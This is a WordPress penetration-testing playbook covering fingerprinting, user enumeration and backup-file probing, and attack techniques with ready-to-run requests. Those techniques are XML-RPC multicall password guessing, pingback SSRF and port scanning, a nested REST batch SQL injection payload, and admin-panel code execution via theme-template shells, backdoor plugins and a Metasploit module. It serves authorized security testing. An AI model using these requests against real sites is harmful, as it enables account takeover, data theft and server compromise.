# WordPress Pentest Field Playbook

## Surface Map

| Path | What it is | Operator note |
|---|---|---|
| `/wp-content/uploads/YYYY/MM/file` | Default media upload dir | Layout configurable; enumerate year/month buckets |
| `/wp-content/themes/<slug>/` | Installed themes | Direct PHP hit if server allows execution in theme dirs |
| `/wp-config.php` | DB creds, salts, table prefix, debug flags | High-value disclosure; check `.bak`, `.old`, `.swp`, `.txt`, `~` variants |
| `/wp-login.php`, `/wp-login/`, `/wp-admin/`, `/wp-admin.php`, `/login/` | Login entry points | Directories may be renamed; probe both `.php` and directory forms |
| `/wp-admin/login.php`, `/wp-admin/wp-login.php` | Alternate login paths | Older/renamed installs |
| `/license.txt`, `/readme.html` | Version disclosure | Unpatched "readme.html" convention |
| `/xmlrpc.php` | Legacy XML-RPC | Often still enabled; check `system.listMethods` |
| `/wp-json/` | REST API | `wp/v2/users`, `oembed/1.0/embed`, `oembed/1.0/proxy` |
| `/wp-sitemap.xml` | XML sitemap index | Core ≥ 5.5; enumerates public content |
| `/wp-cron.php` | Scheduled event trigger | Root-level, normally present |
| `/wp-content/plugins/`, `/wp-content/uploads/`, `/wp-includes/` | Plugin/media dirs, core libs | `wp-includes/` is not user content; don't fuzz it as such |
| `index.php`, `wp-activate.php` | Front controller, email activation | `wp-activate.php` used during site setup |

## Authorization Testing by Capability

**When to use:** After authenticating as a low-privilege account, to find privilege gaps that role naming hides.

1. Plugins and site owners can rewrite capabilities. Do not infer rights from a role label.
2. For each role, assert on concrete capabilities (create/publish/edit/delete users, install/activate plugins, edit themes, export content) rather than on the role string.
3. Default baseline:

| Role | Default capability |
|---|---|
| Administrator | Full site control |
| Editor | Publish and manage own and other users' posts |
| Author | Publish and manage own posts |
| Contributor | Write/manage own posts, cannot publish |
| Subscriber | Read content, manage own profile |

4. Treat presence of a nonce as nothing. Nonces are anti-CSRF tokens, not access control. Test the action without the nonce and with a foreign session.

## Passive Version Fingerprinting

**When to use:** First pass on an unknown target, to scope version-specific CVEs.

1. Fetch `license.txt` and `readme.html`; parse the `Version:` line.
2. Grep the homepage source for the generator meta:

```bash
curl -sS https://victim.com/ | grep 'content="WordPress'
```

3. Check CSS/JS asset query strings, which usually carry `?ver=<version>`.
4. Check `wp-sitemap.xml` (core ≥ 5.5) and `/wp-json/` (core ≥ 4.7 exposes a versioned root).

## Plugin and Theme Enumeration

**When to use:** Passive page source misses plugins that are not loaded on the page you fetched.

1. Passive — plugins referenced in the returned HTML:

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://target.example/ \
  | grep -E 'wp-content/plugins/' \
  | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

2. Passive — themes referenced in the returned HTML:

```bash
curl -sS -X GET https://target.example/ \
  | grep -E 'wp-content/themes' \
  | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

3. Passive — all versioned asset URLs, which give plugin/theme versions:

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://target.example/ \
  | grep http | grep -E '\?ver=' \
  | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

4. Active — enumerate candidate plugin/theme slugs from a wordlist, one request per candidate, rate-limited, checking for directory existence (403 vs 404) and for `readme.txt` version headers.
5. Active — fingerprint each confirmed plugin by reading its `readme.txt` (`Stable tag:`) or its main file header (`Plugin Name:`, `Version:`).

## Backup and Migration Archive Exposure

**When to use:** Backup plugins leave archives in web-served paths; archives are frequently publicly downloadable even when the plugin's admin UI is authenticated.

1. Some plugins serve archives by direct URL. If any listing, public link, or plugin source reveals the full filename, the archive is downloadable without auth. Confirm by content, not by status code.
2. WPScan 4.0+ supports `bf` for backup folders; `cb` checks configuration backups, `dbe` checks database exports.

```bash
wpscan --url https://target.example -e cb,dbe,bf
curl -i https://target.example/wp-config.php.bak
```

3. Once a backup folder is confirmed, read its listing or plugin-generated links, then request only known in-scope archives.
4. Generic backup filename probes to try against the web root:

```
wp-config.php.bak
wp-config.php.old
wp-config.php~ 
wp-config.php.save
wp-config.php.swp
wp-config.php.txt
wp-config.bak
wp-config.old
wp-config.txt
.sql
.sql.gz
.sql.zip
.zip
.tar.gz
```

## User Enumeration

**When to use:** Building a username list for credential testing or for targeted privilege checks.

1. Author-ID probing — a 200/30X means the ID exists, 400 means it does not:

```bash
curl -s -I -X GET 'http://blog.example.com/?author=1'
```

2. REST API — enumerate users with published posts:

```bash
curl http://blog.example.com/wp-json/wp/v2/users
```

3. oEmbed — reveals the author of a specific post (only users with at least one post):

```bash
curl 'http://blog.example.com/wp-json/oembed/1.0/embed?url=POST-URL'
```

4. Pages listing may leak internal IP addresses in content or metadata:

```bash
curl http://blog.example.com/wp-json/wp/v2/pages
```

5. Login-form comparison: the error text returned by `/wp-login.php` differs for a valid vs invalid username. Compare the two responses byte-for-byte.

## XML-RPC Surface

**When to use:** `/xmlrpc.php` is enabled and you need a programmatic, rate-bounded way to test auth, file upload, or SSRF behavior.

**Preconditions:** `xmlrpc.php` reachable; XML-RPC not disabled by plugin/config; authorization for credential testing on the target account.

1. Confirm the interface is live and enumerate methods:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>system.listMethods</methodName>
</methodCall>
XML
```

2. Credential test with `wp.getUsersBlogs` — "Incorrect username or password" inside a 200 response means the credentials are bad:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>wp.getUsersBlogs</methodName>
  <params>
    <param><value><string>admin</string></value></param>
    <param><value><string>pass</string></value></param>
  </params>
</methodCall>
XML
```

3. Faster credential testing with `system.multicall` — many credential pairs per single request, so one HTTP request can carry dozens of guesses:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params>
    <param><value><array><data>
      <value><struct>
        <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
        <member><name>params</name><value><array><data>
          <value><string>admin</string></value>
          <value><string>pass</string></value>
        </data></array></value></member>
      </struct></value>
      <value><struct>
        <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
        <member><name>params</name><value><array><data>
          <value><string>editor</string></value>
          <value><string>pass</string></value>
        </data></array></value></member>
      </struct></value>
    </data></array></value></param>
  </params>
</methodCall>
XML
```

4. Media upload with valid credentials (`wp.uploadFile`) — the response contains the resulting path:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>wp.uploadFile</methodName>
  <params>
    <param><value><int>1</int></value></param>
    <param><value><string>username</string></value></param>
    <param><value><string>password</string></value></param>
    <param><value><struct>
      <member><name>name</name><value><string>filename.jpg</string></value></member>
      <member><name>type</name><value><string>mime/type</string></value></member>
      <member><name>bits</name><value><base64>BASE64DATA</base64></value></member>
    </struct></value></param>
  </params>
</methodCall>
XML
```

5. 2FA bypass surface — XML-RPC is a machine interface and historically does not enforce second factors. Valid primary credentials may authenticate here even when the web console demands a second factor. Post-2FA actions are limited, but code-execution paths through plugin/theme operations remain reachable. Test only against accounts you own or are authorized to test.

## Pingback SSRF and Internal Port Probing

**When to use:** `pingback.ping` is exposed by the XML-RPC interface and you need to test server-side request forgery.

**Preconditions:** `pingback.ping` present in `system.listMethods`; explicit authorization for SSRF/port-scan testing.

1. Baseline — make the server fetch a URL you control:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://target/</string></value></param>
    <param><value><string>http://yoursite.com/and_some_valid_blog_post_url</string></value></param>
  </params>
</methodCall>
XML
```

2. Port sweep — vary the port on the source URI and compare response codes and timings:

```bash
curl -sS -X POST https://target.example/xmlrpc.php \
  -H 'Content-Type: text/xml' --data-binary @- <<'XML'
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://target:80/</string></value></param>
    <param><value><string>http://target:8080/</string></value></param>
  </params>
</methodCall>
XML
```

3. Interpretation rules:
   - A single `faultCode` is not proof of an open port.
   - Core validates URLs to reduce SSRF; allowed schemes, destinations, and redirect handling vary by version and configuration.
   - Always calibrate with a known-open and a known-closed destination, and account for timeouts, application errors, and intermediary proxies.
4. Amplification/DoS — `pingback.ping` with your own post URL makes the target send a request to your host. Combine with `system.multicall` to batch many pingbacks in one request. Never run this against a production target without explicit written approval.

## oEmbed Proxy SSRF

**When to use:** The oEmbed proxy route is exposed to the account/role you are testing and you want to confirm server-side fetch behavior.

**Preconditions:** Route exposed to the tested user (some configurations restrict it to logged-in users); outbound egress from the target host to the collaborator address.

1. Probe the proxy with a collaborator URL:

```bash
curl -sS -i "https://wordpress-site.example/wp-json/oembed/1.0/proxy?url=https://<collaborator-host>/"
```

2. Interpretation rules:
   - Modern core routes the fetch through `wp_safe_remote_get()`, which validates the URL and validates redirect targets.
   - Authentication, nonce requirements, allowlists, and network egress policy all change reachability.
   - A failure response may mean SSRF protection works, or simply that the target host cannot reach your collaborator — check egress from the target first.

## wp-cron.php Availability Impact

**When to use:** Assessing whether automated scheduled jobs can be abused for resource exhaustion.

**Preconditions:** Controlled/test environment only; `/wp-cron.php` present at the web root.

1. Confirm the endpoint exists:

```bash
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/wp-cron.php
```

2. WordPress triggers due events during normal page requests and may spawn a non-blocking request to this endpoint.
3. Repeated requests are not inherently heavy, but expensive or poorly locked scheduled jobs create real load. Rate-limit your testing and monitor.
4. Mitigation to note in the report: administrators can set `DISABLE_WP_CRON` and invoke due events from a system scheduler at a controlled interval.

## REST Batch Route Confusion → WP_Query SQL Injection

**When to use:** Only against versions in the vulnerable set below. Outside these ranges this technique does not apply.

**Preconditions / affected versions:**

| Version | Sink (WP_Query) | Pre-auth batch route |
|---|---|---|
| 6.9.0 – 6.9.4 | Yes | Yes |
| 7.0.0 – 7.0.1 | Yes | Yes |
| 6.8.0 – 6.8.5 | Yes | No — do not treat as exposed to the full chain |
| 7.0.3, 7.1.1 and later (patched) | No | No |

1. Confirm the anonymous batch route is reachable. It is available at both paths:

```bash
curl -sS -i -X POST 'https://target.example/wp-json/batch/v1' \
  -H 'Content-Type: application/json' \
  -d '{"requests":[]}'
```

```bash
curl -sS -i -X POST 'https://target.example/?rest_route=/batch/v1' \
  -H 'Content-Type: application/json' \
  -d '{"requests":[]}'
```

2. Understand the mechanism before firing payloads:
   - The batch dispatcher stores matched handlers and validation results in parallel arrays.
   - A malformed subrequest path adds a validation error but no handler, shifting the two arrays' indexes.
   - The next subrequest is therefore validated against one route's schema but executed by another route's callback.
   - Nesting a batch call inside a batch call bypasses the restriction on GET subrequests: the outer mismatch dispatches a body validated as a posts request to the batch handler; the inner mismatch validates `author_exclude` against a posts item route but executes the posts collection route.
   - At the sink, `author_exclude` becomes `author__not_in` in `WP_Query`. Array elements are coerced with `absint()`; a scalar passes through unchanged into the `NOT IN (...)` SQL fragment.
   - The distinguishing flaw is the route/schema mismatch that lets a scalar reach the sink. UNION-based extraction is a later step, not the flaw itself.
3. Build the nested request. The malformed `http://:` paths are intentional — the payload lives in the JSON body, not the URL. Adapt field values to the instance:

```bash
curl -sS -X POST 'https://target.example/wp-json/batch/v1' \
  -H 'Content-Type: application/json' --data-binary @- <<'JSON'
{
  "requests": [
    {
      "path": "/wp/v2/posts",
      "method": "POST",
      "body": {
        "author_exclude": "1"
      }
    },
    {
      "path": "http://:",
      "method": "POST",
      "body": {
        "requests": [
          {
            "path": "/wp/v2/posts/",
            "method": "GET",
            "body": {
              "author_exclude": "1"
            }
          }
        ]
      }
    }
  ]
}
JSON
```

4. Validate the sink with a boolean condition on a lab instance before attempting extraction. Escalation to administrator account creation and plugin-based code execution was demonstrated on the default configuration; confirm those stages individually on the target.
5. Do not run this chain on a version outside the table without re-validating the mechanism.

## Panel RCE via Theme Editor

**When to use:** You hold administrator credentials and the built-in code editor is enabled.

**Preconditions:** Admin access; Appearance → Theme Editor available (disabled by many hosts); PHP execution permitted in the theme directory.

1. Log in and open Appearance → Theme Editor → the 404 template (right-hand panel).
2. Replace the template body with a PHP shell.
3. Trigger the template through a route that renders it. If the web server permits direct PHP execution inside theme directories, request it directly:

```bash
curl -sS 'http://10.11.1.234/wp-content/themes/twentytwelve/404.php'
```

4. Theme slug differs per install — confirm the active theme directory name first (`/wp-content/themes/`), and test a second slug `default` if the site genuinely contains a theme named `default`:

```bash
curl -sS 'http://target.example/wp-content/themes/default/404.php'
```

## Plugin Upload and Activation RCE

**When to use:** You have administrator credentials and need code execution where the theme editor is disabled.

**Preconditions:** Admin access; ability to upload plugin packages; `DISALLOW_FILE_EDIT`/`DISALLOW_FILE_MODS` not blocking uploads.

1. Build a PHP backdoor and package it as a plugin zip (folder containing a main PHP file with the plugin header).
2. Dashboard → Plugins → Add New → Upload Plugin.
3. Upload the zip, then click Install Now → Proceed.
4. Even when installation appears to do nothing, confirm the artifact landed: check Media (uploads) for the shell and note its URL.
5. Request the shell URL to execute the reverse shell.

### Editing an active plugin when direct file access is denied

**When to use:** Admin access, file editor enabled, and the web server blocks direct HTTP access to plugin PHP files.

1. Confirm the block: a plugin-directory `.htaccess` commonly returns 403 for direct requests, e.g. to `akismet.php`.
2. Do not conclude "no execution" from that 403. A request that routes through the WordPress bootstrap loads the active plugin anyway, so modified plugin PHP executes in the web-server context.
3. Test with a route that loads WordPress (the homepage or any front-end route). Static-file paths that bypass the bootstrap will not trigger plugin code.
4. Precondition caveat: this requires administrator access and an enabled file editor.

### Uploading a known-vulnerable plugin and exploiting it

**When to use:** Admin access and you need code execution from an unmodified dashboard workflow.

1. Obtain the vulnerable plugin package (e.g. from a public advisory/advisory-PoC archive) — this is a plugin whose known vulnerability you intend to exercise.
2. Dashboard → Plugins → Add New → Upload Plugin; upload the zip.
3. Activate the plugin.
4. Exploit the known vulnerability in the activated plugin. Example: `reflex-gallery` is exploitable once active.
5. Metasploit path to a shell session:

```
use exploit/unix/webapp/wp_admin_shell_upload
```

6. Stop after the shell is established; document the exact plugin version, the vulnerable code path, and the required privilege level.

## Automated Enumeration

**When to use:** To cover breadth quickly, then manually verify every hit.

1. cmsmap fingerprinting:

```bash
cmsmap -s http://www.domain.com -t 2 -a "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:69.0) Gecko/20100101 Firefox/69.0"
```

2. WPScan — enumerate plugins, themes, and test authorized accounts. API quotas vary; supply a token:

```bash
wpscan --rua -e ap,at,tt,cb,dbe,u,m \
  --url http://www.domain.com \
  [--plugins-detection aggressive] \
  --api-token <TOKEN> \
  --passwords /usr/share/wordlists/external/SecLists/Passwords/probable-v2-top1575.txt
```

3. To test a specific account in an authorized assessment, add:

```
-U admin
```

4. Nuclei WordPress workflow — fingerprints the site, then runs templates tagged `wordpress`:

```bash
nuclei -u https://target.example -w workflows/wordpress-workflow.yaml
```

5. Verification rule: a template match may only establish a version or an exposed path. Manually confirm each finding's response body and impact.

## One-Bit File Tampering (CTF-Only Curiosity)

**When to use:** Only in an explicitly scoped, single-bit-corruption lab or CTF.

**Preconditions:** Ability to flip exactly one bit in one file of the WordPress installation.

1. The tampering target in the original challenge was the password-check condition in `/var/www/html/wp-includes/user.php`:

```php
if ( ! wp_check_password( $password, $user->user_pass, $user->ID ) ) {
	return new WP_Error(
```

2. The byte offset used (5389 in that challenge) is build-specific and does not transfer. Locate the offset of the comparison yourself in the target's own file.
3. This is not a general WordPress attack technique; do not apply it outside a controlled lab.
